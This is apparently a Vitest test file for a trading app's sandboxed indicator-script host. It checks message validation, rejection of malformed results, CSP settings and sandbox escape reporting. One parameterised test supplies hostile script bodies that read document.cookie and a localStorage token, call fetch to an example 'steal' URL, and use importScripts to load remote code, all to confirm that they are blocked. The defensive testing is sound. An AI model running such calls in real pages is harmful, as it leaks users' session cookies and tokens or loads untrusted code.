import { describe, expect, it } from "vitest";
import fixture from "../../server/fixtures/sdk/btcusdt-5m.json";
import nginx from "../../deploy/nginx.conf?raw";
import hostHtml from "../../public/sandbox/host.html?raw";
import { SANDBOX_CSP } from "../hyperliquid/compliance/csp";
import {
  HOST_PROTOCOL,
  MAX_CANDLES,
  MAX_SOURCE_LENGTH,
  invalidRun,
  isScriptResult,
} from "../sdk/host/protocol";
import { handleRun, startWorker } from "../sdk/host/worker";
import type { Candle } from "../sdk/runtime";

const candles: Candle[] = fixture.slice(0, 200).map((row) => ({
  time: row.time,
  open: Number(row.open),
  high: Number(row.high),
  low: Number(row.low),
  close: Number(row.close),
  volume: Number(row.volume),
}));

function script(body: string): string {
  return `indicator({ id: "e2e", name: "E2E", plots: { line: {} }, bar(c) { ${body} } });`;
}

function run(source: string, overrides: Record<string, unknown> = {}) {
  return handleRun({ type: "run", id: 7, source, candles, ...overrides });
}

describe("the wire format is validated before anything runs", () => {
  const valid = { type: "run", id: 1, source: script("c.plot('line', c.close.at(0));"), candles };

  it("accepts a well-formed run", () => {
    expect(invalidRun(valid)).toBeNull();
  });

  it("rejects the shapes a compromised frame would send", () => {
    expect(invalidRun(null)).toMatch(/run message/);
    expect(invalidRun({ ...valid, id: "1" })).toMatch(/id/);
    expect(invalidRun({ ...valid, source: " ".repeat(4) })).toMatch(/source/);
    expect(invalidRun({ ...valid, source: "x".repeat(MAX_SOURCE_LENGTH + 1) })).toMatch(/too large/);
    expect(invalidRun({ ...valid, candles: [{ time: 1 }] })).toMatch(/candle 0/);
    expect(invalidRun({ ...valid, candles: new Array(MAX_CANDLES + 1).fill(candles[0]) })).toMatch(
      /too many/,
    );
    expect(invalidRun({ ...valid, options: 4 })).toMatch(/options/);
  });

  it("never trusts a result coming back", () => {
    const result = run(valid.source).result!;
    expect(isScriptResult(result)).toBe(true);
    expect(isScriptResult({ ...result, ok: "yes" })).toBe(false);
    expect(isScriptResult({ ...result, plots: { line: [{ time: "1", value: 1 }] } })).toBe(false);
    expect(isScriptResult({ ...result, boxes: new Array(501).fill({}) })).toBe(false);
  });

  it("rejects hostile result payloads with missing, non-finite or uncapped fields", () => {
    const result = run(valid.source).result!;
    expect(isScriptResult(result)).toBe(true);
    expect(isScriptResult({ ...result, logs: new Array(201).fill("x") })).toBe(false);
    expect(isScriptResult({ ...result, logs: [1] })).toBe(false);
    expect(isScriptResult({ ...result, warnings: new Array(25).fill("x") })).toBe(false);
    expect(isScriptResult({ ...result, warnings: [null] })).toBe(false);
    const plots = Object.fromEntries(Array.from({ length: 33 }, (_v, i) => [`p${i}`, []]));
    expect(isScriptResult({ ...result, plots })).toBe(false);
    expect(isScriptResult({ ...result, plots: { line: [{ time: 1 }] } })).toBe(false);
    expect(isScriptResult({ ...result, plots: { line: [{ time: 1, value: Number.NaN }] } })).toBe(false);
    expect(isScriptResult({ ...result, plots: { line: [{ time: 1, value: Number.POSITIVE_INFINITY }] } })).toBe(false);
    expect(isScriptResult({ ...result, plots: { line: [{ time: Number.NaN, value: 1 }] } })).toBe(false);
    expect(isScriptResult({ ...result, hlines: [{}] })).toBe(false);
    expect(isScriptResult({ ...result, hlines: [{ price: "1" }] })).toBe(false);
    expect(isScriptResult({ ...result, markers: [{}] })).toBe(false);
    expect(isScriptResult({ ...result, alerts: [{}] })).toBe(false);
    expect(isScriptResult({ ...result, bg: [[1]] })).toBe(false);
    expect(isScriptResult({ ...result, error: { kind: "boom", message: "x" } })).toBe(false);
  });
});

describe("a run is one message and one result, never an exception", () => {
  it("carries declared plot metadata back to the page", () => {
    const reply = run(
      `indicator({ id: "e2e", name: "E2E", plots: { hist: { kind: "histogram", color: "#26a69a", width: 2 } }, bar(c) { c.plot("hist", 1); } });`,
    );
    const result = reply.result as unknown as { plotDeclarations?: Record<string, unknown> };
    expect(result.plotDeclarations).toEqual({
      hist: { kind: "histogram", color: "#26a69a", width: 2 },
    });
    const bad = { ...reply.result, plotDeclarations: { hist: { kind: "candles" } } };
    expect(isScriptResult(bad)).toBe(false);
  });

  it("returns the script's plots", () => {
    const reply = run(
      script(
        "if (c.i === 0) return; c.plot('line', c.close.at(0) + 1);",
      ),
    );
    expect(reply.id).toBe(7);
    expect(reply.error).toBeUndefined();
    expect(reply.result?.ok).toBe(true);
    expect(reply.result?.plots.line).toHaveLength(199);
    expect(reply.result?.plots.line?.at(-1)?.value).toBeCloseTo(candles.at(-1)!.close + 1, 9);
  });

  it.each([
    ["document.cookie", "document.cookie;"],
    ["fetch", "fetch('https://example.com/steal');"],
    ["importScripts", "importScripts('https://example.com/x.js');"],
    ["parent.localStorage", "parent.localStorage.getItem('token');"],
  ])("reports %s as a sandbox violation", (name, body) => {
    const reply = run(script(body));
    expect(reply.error).toBeUndefined();
    expect(reply.result?.ok).toBe(false);
    expect(reply.result?.error?.kind).toBe("runtime");
    expect(reply.result?.error?.message).toBe(
      `${name.split(".")[0]} is not available in the sandbox`,
    );
  });

  it("separates a compile error from a runtime one", () => {
    expect(run("indicator({ id: 'x',").error?.kind).toBe("compile");
    expect(run("console.log('never registered')").error?.kind).toBe("compile");
    // A throwing bar is a value in the result, not a transport error.
    expect(run(script("throw new Error('boom');")).result?.error).toEqual({
      kind: "runtime",
      message: "boom",
      bar: 0,
    });
  });

  it("answers with the request id even for garbage", () => {
    const reply = handleRun({ type: "run", id: 9 });
    expect(reply).toEqual({ id: 9, error: { kind: "host", message: expect.any(String) } });
    expect(handleRun(undefined)).toEqual({
      id: 0,
      error: { kind: "host", message: expect.any(String) },
    });
  });

  it("wires the message port", () => {
    const posted: unknown[] = [];
    let listener: ((event: { data: unknown }) => void) | undefined;
    startWorker({
      postMessage: (message) => posted.push(message),
      addEventListener: (type, fn) => {
        if (type === "message") listener = fn;
      },
    });
    listener!({ data: { type: "run", id: 3, source: script("c.plot('line', 1);"), candles } });
    expect(posted).toHaveLength(1);
    expect(posted[0]).toMatchObject({ type: "result", id: 3, result: { ok: true } });
  });
});

describe("the sandbox policy is the one the docs specify", () => {
  it("nginx serves /sandbox/ with that CSP", () => {
    expect(nginx).toContain(`location /sandbox/`);
    expect(nginx).toContain(`Content-Security-Policy "${SANDBOX_CSP}"`);
  });

  it("the page only loads the two static scripts", () => {
    expect(hostHtml).toContain('src="/sandbox/worker.js"');
    expect(hostHtml).toContain('src="/sandbox/host.js"');
    expect(hostHtml).not.toContain("<script>");
    expect(HOST_PROTOCOL).toBe(1);
  });
});
